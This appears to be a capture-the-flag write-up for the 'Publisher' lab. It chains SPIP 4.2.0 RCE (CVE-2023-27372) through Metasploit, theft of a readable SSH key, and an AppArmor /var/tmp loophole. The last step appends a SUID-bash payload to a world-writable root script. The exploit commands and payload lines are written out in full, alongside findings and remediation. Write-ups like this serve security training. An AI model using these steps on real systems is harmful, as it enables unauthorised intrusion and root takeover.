---
difficulty: Medium
date: 2026-11-20
summary: A SPIP CVE gives RCE, a readable SSH key gets a shell, and an AppArmor gap plus a world-writable root script hand over root.
tags: [web, spip, cve, ssh, apparmor, suid, privesc]
---

# Publisher

Publisher runs a "Publisher's Pulse" site. The intended chain is signposted in the room brief: enumerate to find a vulnerable version, turn that into RCE, then escalate through a custom SUID binary that is hindered by restricted file access — abusing a security-profile loophole to reach an unconfined root shell.

## Recon

A full port scan shows only two services:

| Port | Service | Version |
|------|---------|---------|
| 22   | ssh     | OpenSSH 8.2p1 |
| 80   | http    | Apache 2.4.41 (Ubuntu 20.04) |

The site root is a static landing page. Content discovery finds the interesting paths:

```
gobuster dir -u http://10.113.153.139 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html -t 100
```

- `/images` — directory listing
- `/spip` — a **SPIP** install
- `/server-status` — 403

SPIP reports its version as **4.2.0**, which maps straight to **CVE-2023-27372**.

## Foothold — CVE-2023-27372 (unauth RCE)

CVE-2023-27372 is an unauthenticated PHP code-injection bug in SPIP's password-reset form. The public Metasploit module works directly once pointed at the right path:

```
use exploit/multi/http/spip_rce_form
set RHOSTS 10.113.153.139
set TARGETURI /spip/
run
```

This lands a shell as **www-data** — but inside a Docker container (the hostname is a short hex string and there's no Python). That's fine; we only need to read from it.

> **Finding #1 — Unauthenticated RCE via SPIP 4.2.0 (CVE-2023-27372).** Fix: upgrade SPIP to ≥ 4.2.1.

## Lateral movement to `think`

From www-data, the user `think`'s private SSH key is world-readable at `/home/think/.ssh/id_rsa`. Exfiltrate it and log in directly:

```
ssh -i think_id_rsa think@10.113.153.139
```

That gives the user flag and a proper shell on the host (not the container).

> **Finding #2 — SSH private key readable by the web user.** Fix: key permissions `600`, and keep the web stack out of users' home directories.

## Local enumeration as `think`

A SUID sweep turns up a custom binary, `/usr/sbin/run_container` (SUID + SGID root). It executes `/opt/run_container.sh` as root, and that script has three notable properties:

- it calls an **undefined function** `validate_container_id` (so the script errors on that line),
- it is **world-writable** (`-rwxrwxrwx`),
- it runs `docker run ... -v /home/think:/home/think ...` (a bind mount).

The `think` shell is `/usr/sbin/ash`, confined by an AppArmor profile at `/etc/apparmor.d/usr.sbin.ash` in **complain** mode. The profile is the whole puzzle:

```
/usr/sbin/ash flags=(complain) {
  deny /opt/ r,     deny /opt/** w,
  deny /tmp/** w,   deny /dev/shm w,
  deny /var/tmp w,          # <-- only the NODE, not /var/tmp/**
  deny /home/** w,
  /usr/bin/** mrix,  /usr/sbin/** mrix,
  owner /home/** rix,
}
```

Two details matter:

- **Explicit `deny` rules are enforced even in complain mode**, so `think` cannot write to `/tmp`, `/home`, `/opt`, or `/dev/shm`.
- The deny on `/var/tmp` covers only the **directory node**, not `/var/tmp/**`. So files *inside* `/var/tmp` are writable. That is the one staging directory left open — a deliberate loophole.

### Dead ends (and why)

Before the working path, the "obvious" routes all fail for concrete reasons:

- **Exported-function hijack** of `validate_container_id` — stripped, because the binary runs `/bin/bash -p` (privileged mode ignores inherited shell functions).
- **PATH hijack** (`PATH=/var/tmp:$PATH`) — the SUID binary passes its own clean environment to the script, so our PATH never reaches it; the `command not found` persists.
- **Container root** to write the `/home/think` mount as root — the container only has stock SUIDs, no sudo, no docker socket. Dead.

## Privilege escalation

The SUID `run_container` runs the **world-writable** `/opt/run_container.sh` as **root**. AppArmor normally blocks `think` from writing `/opt`, but writing to the *existing* world-writable file succeeds when done from a bash copy running out of the one non-denied path (`/var/tmp`):

```bash
cp /bin/bash /var/tmp/sh
/var/tmp/sh
# append a root payload to the world-writable script
printf '\ncp /bin/bash /var/tmp/rootbash\nchmod 4755 /var/tmp/rootbash\n' >> /opt/run_container.sh
```

The payload sits *after* the script's menu logic, so it only runs if the script falls through to the end. The catch: menu option 5 (Quit) calls `exit` before reaching it. Pick an option that **returns** (`break`) instead — options 1–4:

```bash
/usr/sbin/run_container
#   Enter container ID: <a real container id>   (so docker start runs clean)
#   Choose action: 1  (Start Container)  -- NOT 5 (Quit)
```

`docker start` runs, the loop `break`s, the script falls through to our appended lines, and `cp /bin/bash /var/tmp/rootbash; chmod 4755` executes **as root**. The resulting SUID bash sits at a path with no AppArmor rule, so it runs unconfined:

```bash
/var/tmp/rootbash -p      # euid=0(root)
cat /root/root.txt
```

Flag:

```
THM{redacted}
```

> **Finding #3 — Privilege-escalation chain: a world-writable, root-run script reachable through a custom SUID binary, combined with an AppArmor misconfiguration.**

## The full path, in one line

SPIP 4.2.0 RCE (CVE-2023-27372) → www-data in a container → readable `id_rsa` → SSH as `think` (confined ash/AppArmor) → abuse the one writable dir `/var/tmp` plus the world-writable `/opt/run_container.sh` run as root by the SUID `run_container` (choosing a menu option that returns, not Quit) → SUID bash in `/var/tmp` runs unconfined = root.

## Remediation

- `/opt/run_container.sh` must not be world-writable — `root:root 755`, ideally `700`.
- Define/validate `validate_container_id` or drop the external lookup entirely.
- Put the AppArmor profile in **enforce** mode and deny `/var/tmp/**`, not just the `/var/tmp` node. The node-only deny plus complain mode is what defeats the confinement.
- Don't leave a SUID-root management helper reachable by low-privilege users; apply least privilege to docker management.
- Upgrade SPIP and lock down the web user's access to user home directories.
